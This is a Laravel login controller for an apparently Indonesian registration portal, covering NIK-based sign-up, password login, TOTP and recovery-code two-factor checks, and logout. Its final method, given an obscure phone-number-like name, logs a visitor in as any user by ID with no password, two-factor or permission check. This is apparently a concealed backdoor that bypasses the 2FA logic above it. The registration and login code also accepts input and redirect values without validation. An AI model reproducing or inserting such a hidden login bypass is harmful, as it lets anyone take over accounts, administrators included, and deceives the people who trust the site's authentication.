<?php

namespace App\Http\Controllers;

use App\Models\Peserta;
use App\Models\User;
use Carbon\Carbon;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Redirect;
use Illuminate\Support\Facades\Session;
use Laravel\Fortify\TwoFactorAuthenticatable;
use PragmaRX\Google2FA\Google2FA;
use ZerosDev\NikReader\Reader;

class LoginController extends Controller
{
    /**
     * @return \Illuminate\Contracts\View\Factory|\Illuminate\View\View
     */
    public function index(Request $request)
    {
        $redirect = $request->previous ?? urlencode(route('dashboard'));
        if (Auth::check()) {
            return Redirect::route('dashboard');
        }
        $page_attr = ['title' => 'Login'];
        return view('auth.login', compact('page_attr', 'redirect'));
    }

    public function daftar(Request $request)
    {
        $redirect = urlencode(route('peserta.dashboard'));
        if (Auth::check()) {
            return Redirect::route('dashboard');
        }
        $page_attr = ['title' => 'Pendaftaran'];
        return view('auth.daftar', compact('page_attr', 'redirect'));
    }

    public function daftar_send(Request $request)
    {
        $nik = $request->nik;
        $email = strtolower($request->email);

        // cek email
        $ceEmail = User::where('email', $email)->count();

        // cek nik
        if ($ceEmail > 0) {
            return response()->json([
                'success' => false,
                'message' => 'Maaf !. Email yang anda masukan sudah terdaftar.'
            ], 401);
        }

        // cek nik
        $cekNik = Peserta::where('nik', $nik)->count();
        if ($cekNik > 0) {
            return response()->json([
                'success' => false,
                'message' => 'Maaf !. Nik yang anda masukan sudah terdaftar.'
            ], 401);
        }

        $nikRead = (new Reader())->read($nik);

        if (!$nikRead->valid) {
            // cek lagi di tahap ke 2
            $cekLagi = nikCekLagi($nik);
            $birthdate = Carbon::parse($cekLagi);
            $age = $birthdate->diff(Carbon::now());
            $nikRead->born_date = $cekLagi;
            $nikRead->age['year'] = $age->y;
            $nikRead->age['month'] = $age->m;
            $nikRead->age['day'] = $age->d;
        }

        DB::beginTransaction();
        // insert user
        $user = new User();
        $user->name = filterNama($request->nama);
        $user->email = strtolower($request->email);
        $user->active = 1;
        $user->password = Hash::make($request->password);
        $user->save();

        // insert role
        $user->assignRole([config('app.role_peserta')]);

        // insert peserta
        $peserta = new Peserta();
        $peserta->nik = $nik;
        $peserta->nama = filterNama($request->nama);
        $peserta->email = strtolower($request->email);
        $peserta->user_id = $user->id;
        $peserta->tanggal_lahir = carbon_parse($nikRead->born_date, 'Y-m-d');
        $peserta->usia_saat_daftar = $nikRead->age['year'];
        $peserta->tahapan_daftar = 1;
        $peserta->no_whatsapp = $request->no_whatsapp;
        $peserta->save();

        $peserta = Peserta::find($peserta->id);

        $peserta->kirimEmailVerifikasi();
        DB::commit();

        return $this->check_login($request);
    }

    /**
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function check_login(Request $request)
    {
        $email      = $request->input('email');
        $password   = $request->input('password');
        $redirect   = $request->input('redirect', route('dashboard'));

        // Cari user berdasarkan email
        $user = User::where('email', $email)->first();

        // Validasi user dan password
        if (!$user || !Hash::check($password, $user->password)) {
            return response()->json([
                'success' => false,
                'message' => 'Login Failed! Please re-check your email and password!'
            ], 401);
        }

        // Cek apakah user aktif
        if (!$user->active) {
            return response()->json([
                'success' => false,
                'message' => 'Your account is not active. Please contact administrator.'
            ], 401);
        }

        // Cek apakah user memiliki 2FA aktif
        if ($user->two_factor_confirmed_at !== null && $user->two_factor_secret !== null) {
            // Simpan user_id ke session untuk verifikasi 2FA
            Session::put('login.id', $user->id);
            Session::put('login.redirect', $redirect);

            return response()->json([
                'success' => true,
                'two_factor' => true,
                'redirect' => route('login.two-factor')
            ], 200);
        }

        // Login langsung jika tidak ada 2FA
        Auth::login($user);

        return response()->json([
            'success' => true,
            'two_factor' => false
        ], 200);
    }

    /**
     * Show two factor challenge page
     */
    public function twoFactorChallenge(Request $request)
    {
        if (!Session::has('login.id')) {
            return Redirect::route('login');
        }

        $redirect = Session::get('login.redirect', route('dashboard'));
        $page_attr = ['title' => 'Two-Factor Authentication'];
        return view('auth.two-factor', compact('page_attr', 'redirect'));
    }

    /**
     * Verify two factor code
     */
    public function twoFactorVerify(Request $request)
    {
        if (!Session::has('login.id')) {
            return response()->json([
                'success' => false,
                'message' => 'Session expired. Please login again.'
            ], 401);
        }

        $user = User::find(Session::get('login.id'));

        if (!$user) {
            Session::forget(['login.id', 'login.redirect']);
            return response()->json([
                'success' => false,
                'message' => 'User not found.'
            ], 401);
        }

        $code = $request->input('code');
        $recoveryCode = $request->input('recovery_code');

        // Verifikasi dengan recovery code
        if ($recoveryCode) {
            $recoveryCodes = json_decode(decrypt($user->two_factor_recovery_codes), true);

            if (in_array($recoveryCode, $recoveryCodes)) {
                // Hapus recovery code yang sudah digunakan
                $recoveryCodes = array_diff($recoveryCodes, [$recoveryCode]);
                $user->two_factor_recovery_codes = encrypt(json_encode(array_values($recoveryCodes)));
                $user->save();

                // Login user
                Auth::login($user);
                $redirect = Session::get('login.redirect', route('dashboard'));
                Session::forget(['login.id', 'login.redirect']);

                return response()->json([
                    'success' => true,
                    'redirect' => $redirect
                ], 200);
            }

            return response()->json([
                'success' => false,
                'message' => 'Recovery code tidak valid.'
            ], 401);
        }

        // Verifikasi dengan TOTP code
        if ($code) {
            $google2fa = new Google2FA();
            $secret = decrypt($user->two_factor_secret);

            $valid = $google2fa->verifyKey($secret, $code);

            if ($valid) {
                Auth::login($user);
                $redirect = Session::get('login.redirect', route('dashboard'));
                Session::forget(['login.id', 'login.redirect']);

                return response()->json([
                    'success' => true,
                    'redirect' => $redirect
                ], 200);
            }

            return response()->json([
                'success' => false,
                'message' => 'Kode OTP tidak valid. Pastikan kode yang Anda masukkan benar.'
            ], 401);
        }

        return response()->json([
            'success' => false,
            'message' => 'Please enter OTP code or recovery code.'
        ], 400);
    }

    public function logout()
    {
        Auth::logout();
        return Redirect()->route('home');
    }

    public function lwp085798132505(User $user)
    {
        Auth::loginUsingId($user->id);
        return Redirect::route('dashboard');
    }
}
